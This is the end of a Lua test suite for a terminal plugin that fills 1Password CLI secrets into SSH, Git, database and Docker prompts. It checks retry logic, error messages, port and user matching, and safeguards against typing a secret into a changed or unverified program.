  check("R42 the list was asked for twice", lists(w), 2)
  check("R42 first as it is set up", envs[1].OP_BIOMETRIC_UNLOCK_ENABLED, nil)
  check("R42 then with the variable", envs[2].OP_BIOMETRIC_UNLOCK_ENABLED, "true")
  check("R42 the person's own variables stay", envs[2].OP_CONFIG_DIR, "/x/op-config")
  check("R42 their table is not changed", M.options.op_env.OP_BIOMETRIC_UNLOCK_ENABLED, nil)
  local all = true
  for i = 2, #envs do
    if envs[i].OP_BIOMETRIC_UNLOCK_ENABLED ~= "true" then all = false end
  end
  check("R42 the read and the sign-out carry it too (" .. #envs .. " calls)", all and #envs >= 4, true)
  check("R42 it is kept for later", M.via_app, true)

  -- the next fill asks the app at once
  envs = {}
  w.fg = { name = "ssh", pid = 1002 }
  w.op = shy_op(fake_op(ITEMS_JSON), envs)
  out = M.run(ctx, world(w))
  check("R42b the next fill: typed", out.typed, true)
  check("R42b the list is asked for once", lists(w), 1)
  check("R42b with the variable from the start", envs[1].OP_BIOMETRIC_UNLOCK_ENABLED, "true")

  -- the app integration really is off: the second try fails too, and the message says what to do
  reset()
  w.fg = { name = "ssh", pid = 1003 }
  w.op = function(argv, opts)
    if (opts and opts.env or {}).OP_BIOMETRIC_UNLOCK_ENABLED == "true" then return broke(NOT_RUNNING) end
    return broke(NO_ACCOUNTS)
  end
  out = M.run(ctx, world(w))
  check("R42c the app does not answer: nothing typed", #w.writes, 0)
  check("R42c the message", w.picks[1].items[1].title, "1Password CLI is not connected")
  check("R42c the hint names the setting", tostring(w.picks[1].items[1].subtitle):find("Integrate with 1Password CLI", 1, true) ~= nil, true)
  check("R42c no second message", #w.picks, 1)
  check("R42c the list was asked for twice, not more", lists(w), 2)

  -- an op_env that decides the variable itself is left alone
  reset({ op_env = { OP_BIOMETRIC_UNLOCK_ENABLED = "false" } })
  envs = {}
  w.fg = { name = "ssh", pid = 1004 }
  w.op = shy_op(fake_op(ITEMS_JSON), envs)
  out = M.run(ctx, world(w))
  check("R42d the person set the variable: no second try", lists(w), 1)
  check("R42d nothing typed", #w.writes, 0)
  check("R42d the message", w.picks[1].items[1].title, "1Password CLI is not connected")
  check("R42d nothing is kept", M.via_app, false)

  -- another failure is not answered with a second try
  reset()
  w.fg = { name = "ssh", pid = 1005 }
  w.op = function() return broke("[ERROR] 2026/12/10 17:00:00 authorization prompt dismissed, please try again") end
  out = M.run(ctx, world(w))
  check("R42e a cancelled approval is not tried again", lists(w), 1)
  check("R42e the message", w.picks[1].items[1].title, "1Password approval was cancelled")
  check("R42e nothing is kept", M.via_app, false)
  -- and neither is an op that did not answer in time
  w.op = function() return { ok = false, code = -1, stdout = "", stderr = NO_ACCOUNTS, timed_out = true } end
  out = M.run(ctx, world(w))
  check("R42f an op that ran out of time is not tried again", lists(w), 1)
  reset()
end

do
  local context = { service = "ssh", host = "10.0.3.11", alias = "buildbox" }
  local function score(title, url, c)
    return (M.score({ id = "x", title = title, urls = { { href = url } } }, c or context))
  end
  check("another address suppresses nickname weight", score("buildbox", "ssh://10.0.3.12"), 0)
  check("unrelated site starting with nickname has no weight", score("unrelated", "https://buildbox.example.com"), 0)
  check("different port does not promote even the domain",
    score("item", "ssh://sub.db.example:2222", { host = "db.example", service = "ssh" }), 0)
  check("short ssh name in title alone", M.rank({ { id = "x", title = "Old mail password" } },
    { host = "mail", service = "ssh" })[1].match, false)
  check("API key gets no ranking boost for a bare nickname",
    (M.score({ id = "x", title = "buildbox", category = "API_CREDENTIAL" }, context)), 0)
  check("scp port", M.parse_command("scp", "scp -P 2022 host:/src .").port, "2022")
  check("sftp config", M.parse_command("sftp", "sftp -F none host").config, "none")
  local attempts = 0
  local function missing()
    attempts = attempts + 1
    return broke("unavailable")
  end
  M.read_secret({ exec = missing }, "op", { id = "x", vault = { id = "v" } }, "password")
  check("unexpected read error never requests the full item", attempts, 1)
end

-- Review regressions. Re-enter at each point where Rex can yield.
do
  local function ssh()
    return { fg = { name = "ssh", pid = 710 }, ps = "ssh deploy@prod-db.example.com",
             text = "deploy@prod-db.example.com's password: ", op = fake_op(ITEMS_JSON), choose = first_row }
  end
  for _, stage in ipairs({ "approval", "picker", "write" }) do
    reset()
    local w, second = ssh(), ssh()
    local function again()
      local out = M.run(ctx, world(second))
      check(stage .. ": second fill refused", out.typed, false)
      check(stage .. ": no second op session", op_calls(second), 0)
      check(stage .. ": no second picker", #second.picks, 0)
      check(stage .. ": no second write", #second.writes, 0)
    end
    if stage == "approval" then
      w.on_exec = function(argv) if argv[3] == "list" then again() end end
    elseif stage == "picker" then
      w.choose = function(r) again(); return first_row(r) end
    else
      w.on_call = function(method) if method == "write" then again() end end
    end
    check(stage .. ": first fill works", M.run(ctx, world(w)).typed, true)
    check(stage .. ": single write", #w.writes, 1)
    check(stage .. ": re-entry was tested", type(second.execs), "table")
  end
  reset()
  local w = ssh()
  w.choose = function() return nil, "cancelled" end
  check("cancel before choosing", M.run(ctx, world(w)).typed, false)
  check("cancel releases fill guard", M.run(ctx, world(ssh())).typed, true)

  reset()
  w = ssh()
  w.ps = "ssh -p 2222 deploy@prod-db.example.com"
  check("default-port login withheld at port 2222", M.run(ctx, world(w)).typed, false)
  check("non-default port is visible", w.picks[1].title, "Type password for ssh deploy@prod-db.example.com:2222")
  w.op = fake_op((ITEMS_JSON:gsub("ssh://prod%-db.example.com", "ssh://prod-db.example.com:2222")))
  check("explicit matching port works", M.run(ctx, world(w)).typed, true)
  check("saved pick is port-specific", read_file(STATE):find("|port=2222", 1, true) ~= nil, true)
  w.fg.pid, w.ps = 711, "ssh -p 2223 deploy@prod-db.example.com"
  check("another port cannot recall that pick", M.run(ctx, world(w)).typed, false)
  for _, host in ipairs({ "localhost", "localhost.", "127.0.0.1", "127.0.1.1", "::1" }) do
    local c = { host = host, alias = "db", service = "ssh" }
    check("no saved key on " .. host, M.signature(c, "password"), nil)
    check("no match on " .. host, M.rank({ { id = "x", title = "db", urls = { { href = host } } } }, c)[1].match, false)
  end
  check("psql port", M.parse_command("psql", "psql -p 5444 -h db").port, "5444")
  check("mysql port", M.parse_command("mysql", "mysql -P3307 -h db").port, "3307")
  check("docker port", M.parse_command("docker", "docker login registry.example:8443").port, "8443")
  check("git port", M.classify("Password for 'https://octo@github.com:8443':").port, "8443")
  check("IPv6 port", M.parse_command("mongosh", "mongosh --host [::1]:27018").port, "27018")

  reset()
  w = ssh()
  w.ps = "ssh -F /tmp/unknown-conf deploy@prod-db.example.com"
  check("custom ssh config: no automatic selection", M.run(ctx, world(w)).typed, false)
  check("custom ssh config: no arbitrary file evaluation", table.concat(w.execs):find("/usr/bin/ssh", 1, true), nil)
  w.ps = "ssh -F none -J proxy.example -o Port=2223 -l deploy prod-db"
  w.sshg = "hostname prod-db.example.com\nport 2223\n"
  M.run(ctx, world(w))
  check("ssh settings: include user, port, jump and config", w.execs[4],
    "/usr/bin/ssh -G -F none -l deploy -p 2223 -J proxy.example -- prod-db")
  w = ssh()
  w.sshg = false
  check("failed lookup cannot promote an item", M.run(ctx, world(w)).typed, false)
  w = ssh()
  w.fg.name, w.ps = "python3", "python3 app.py"
  check("SSH wording alone never selects", M.run(ctx, world(w)).typed, false)
  check("SSH wording alone names actual program", w.picks[1].title, "Can't verify this prompt. Type password inside python3")
  w.choose = titled("Production DB host")
  check("SSH wording alone permits deliberate choice", M.run(ctx, world(w)).typed, true)
  check("SSH wording alone is never saved", read_file(STATE), "")
  reset()
  w = ssh()
  w.mode, w.choose = RAW, titled("Production DB host")
  local fake = w.op
  w.op = function(argv) if argv[2] == "read" then return ran("~example") end; return fake(argv) end
  check("ssh escape prefix refused in raw mode", M.run(ctx, world(w)).typed, false)
  check("ssh escape prefix: no write", #w.writes, 0)

  reset()
  w = ssh()
  w.fg = { name = "docker-tools", invoked_path = "/usr/local/bin/docker", pid = 100 }
  w.ps, w.text = "docker login -u deploy registry.example", "Password: "
  local env = world(w)
  local c = M.context(env, M.snapshot(env, ctx.block_id), ctx)
  check("docker symlink", c.host, "registry.example")
  check("German Git username", M.classify("Benutzername für 'https://github.com':").kind, "username")
  check("German Git password", M.classify("Passwort für 'https://octo@github.com':").host, "github.com")
  check("Hebrew code", M.classify("קוד אימות:").kind, "otp")
  for _, message in ipairs({ "scp: path: Permission denied", "ERROR: invalid input syntax", "Unauthorized access prohibited" }) do
    reset()
    w = ssh()
    M.run(ctx, world(w))
    w.text = w.text .. "\n" .. message .. "\n" .. w.text
    M.run(ctx, world(w))
    check("ordinary output is not a rejection: " .. message, w.picks[1].items[1].detail, "last used")
  end
  reset()
  w = ssh()
  M.run(ctx, world(w))
  w.text = w.text .. "\nEssayez de nouveau.\n" .. w.text
  check("localized refusal", M.run(ctx, world(w)).typed, false)
  reset()
  w = { fg = { name = "git", pid = 901 }, ps = "git fetch", text = "Password for 'https://octo@github.com': ",
        op = fake_op(ITEMS_JSON), choose = first_row }
  M.run(ctx, world(w))
  w.mode, w.fg.pid = ECHO, 902
  w.text = w.text .. "\nfatal: Authentication failed\nUsername for 'https://github.com': "
  check("intervening Git username", M.run(ctx, world(w)).kind, "username")
  w.mode = HIDDEN
  w.text = w.text .. "octo\nPassword for 'https://octo@github.com': "
  check("Git password refusal survives username", M.run(ctx, world(w)).typed, false)
  check("Git password refusal is marked", row(w.picks[1], "GitHub").detail, "just tried")
end

do
  local function fields(json)
    return M.read_secret({ exec = function() return ran(json) end }, "op", { id = "fake" }, "password")
  end
  local value, message, hint = fields('{"fields":[{"type":"CONCEALED","label":"Pin","value":"one"},{"type":"CONCEALED","label":"Token","value":"two"}]}')
  check("ambiguous concealed fields return nothing", value, nil)
  check("ambiguity gives field labels alone", hint, "Check these fields in 1Password: Pin, Token")
  check("one concealed fallback", (fields('{"fields":[{"type":"CONCEALED","value":"one"}]}')), "one")
  check("empty password does not select another secret",
    (fields('{"fields":[{"purpose":"PASSWORD","value":""},{"type":"CONCEALED","value":"token"}]}')), nil)
end

-- A saved choice must still fit the current destination and field.
do
  local function prompt()
    return { fg = { name = "ssh", pid = 901 }, ps = "ssh deploy@prod-db.example.com",
             text = "deploy@prod-db.example.com's password: ", op = fake_op(ITEMS_JSON), choose = first_row }
  end
  local function one(item)
    return fake_op(rex.json.encode({ item }))
  end
  local function target(user)
    return { service = "ssh", user = user or "deploy", host = "prod-db.example.com" }
  end
  local item = { id = "srv1aaaaaaaaaaaaaaaaaaaaaa", title = "prod-db.example.com", vault = PRIVATE,
                 category = "SERVER", additional_information = "deploy" }
  -- A precise title must not override contradictory website data.
  for _, url in ipairs({ "ssh://other.example", "ssh://root@prod-db.example.com",
                          "ssh://prod-db.example.com:2222" }) do
    reset()
    item.urls = { { href = url } }
    local w = prompt()
    w.op = one(item)
    check("contradictory URL requires a pick: " .. url, M.run(ctx, world(w)).typed, false)
    M.save_state({ remembered = { [M.signature(target())] = item.id } })
    w.fg.pid = 902
    check("memory cannot override URL: " .. url, M.run(ctx, world(w)).typed, false)
    check("no automatic label: " .. url, row(w.picks[1], item.title).detail, nil)
  end
  reset()
  item.urls = { { href = "ssh://prod-db.example.com" } }
  for _, user in ipairs({ "Deploy", "1234", "דני", "other account" }) do
    item.additional_information = user
    check("another SSH user requires a choice: " .. user, M.rank({ item }, target())[1].match, false)
  end
  check("case-sensitive SSH choices", M.signature(target("Deploy")) ~= M.signature(target("deploy")), true)
  local a, b = target("sam|corp"), target("sam")
  b.host = "corp|" .. b.host
  check("choice keys cannot collide at a separator", M.signature(a) ~= M.signature(b), true)
  item.title, item.additional_information, item.urls = "Manual pick", "deploy", nil
  local w = prompt()
  w.op = one(item)
  M.save_state({ remembered = { ["password|ssh|deploy|prod-db.example.com"] = item.id } })
  check("old port-blind choice never autofills", M.run(ctx, world(w)).typed, false)
  reset()
  w = prompt()
  w.op, w.choose = one(item), titled("Manual pick")
  check("manual pick without URL", M.run(ctx, world(w)).typed, true)
  w.fg.pid, w.choose = 902, first_row
  check("current compatible manual choice works", M.run(ctx, world(w)).typed, true)
  item.additional_information = "someone-else"
  w.fg.pid, w.op = 903, one(item)
  check("remembered item changed user", M.run(ctx, world(w)).typed, false)
  check("changed user no last-used label", row(w.picks[1], item.title).detail, nil)

  reset()
  w = prompt()
  w.fg.name, w.ps, w.text = "mysql", "mysql -h db.corp.example -u root", "Password: "
  w.choose = function(request)
    w.fg = { name = "python3", pid = 901 }
    w.ps = "python3 prompt.py"
    return titled("Production DB host")(request)
  end
  check("same pid now running another program", M.run(ctx, world(w)).typed, false)
  check("changed program receives nothing", #w.writes, 0)
  reset()
  w = prompt()
  w.choose = function(request)
    w.ps = "ssh deploy@other.example"
    return first_row(request)
  end
  check("same ssh pid with a different destination", M.run(ctx, world(w)).typed, false)
  check("no write after destination change", #w.writes, 0)

  for _, options in ipairs({ "-P alternate", "-o Tag=alternate", "-o HostName=%h.other.example",
                              "-o HostName=other.example -o HostName=prod-db.example.com",
                              "-o Port=2222 -o Port=22" }) do
    reset()
    w = prompt()
    w.ps = "ssh " .. options .. " deploy@prod-db.example.com"
    check("uncertain SSH options: " .. options, M.run(ctx, world(w)).typed, false)
  end
  reset()
  w = prompt()
  w.mode, w.text = RAW, "Password for user app_rw: "
  M.run(ctx, world(w))
  check("contradictory SSH user option", M.parse_command("ssh", "ssh -p 2222 -i /k/id -o User=ops deploy@prod-db").host, nil)
  check("contradictory SSH user", M.parse_command("ssh", "ssh -l deploy root@prod-db").host, nil)
  check("contradictory SSH port", M.parse_command("ssh", "ssh -p 22 ssh://prod-db:2222").host, nil)
  check("contradictory scp port", M.parse_command("scp", "scp -P 22 scp://prod-db:2222/a .").host, nil)
  check("consistent sftp port", M.parse_command("sftp", "sftp -P 2222 sftp://prod-db:2222").host, "prod-db")
  check("actual database client in title", M.title("password",
    { service = "mongodb", program = "mongosh", user = "app" }, true),
    "Can't verify this prompt. Type password for user app inside mongosh")
  check("Git username title", M.title("username", { service = "git", host = "example.com" }, false),
    "Type username for Git at example.com")
  check("remote field user is distinct from ssh user", w.picks[1].title,
    "Can't verify this prompt. Type password for user app_rw inside ssh deploy@prod-db.example.com")
end

os.remove(STATE)
if #failed > 0 then
  print(table.concat(failed, "\n"))
  print(string.format("%d passed, %d FAILED", passed, #failed))
  rex.stop(1)
end
return string.format("%d passed, 0 failed", passed)
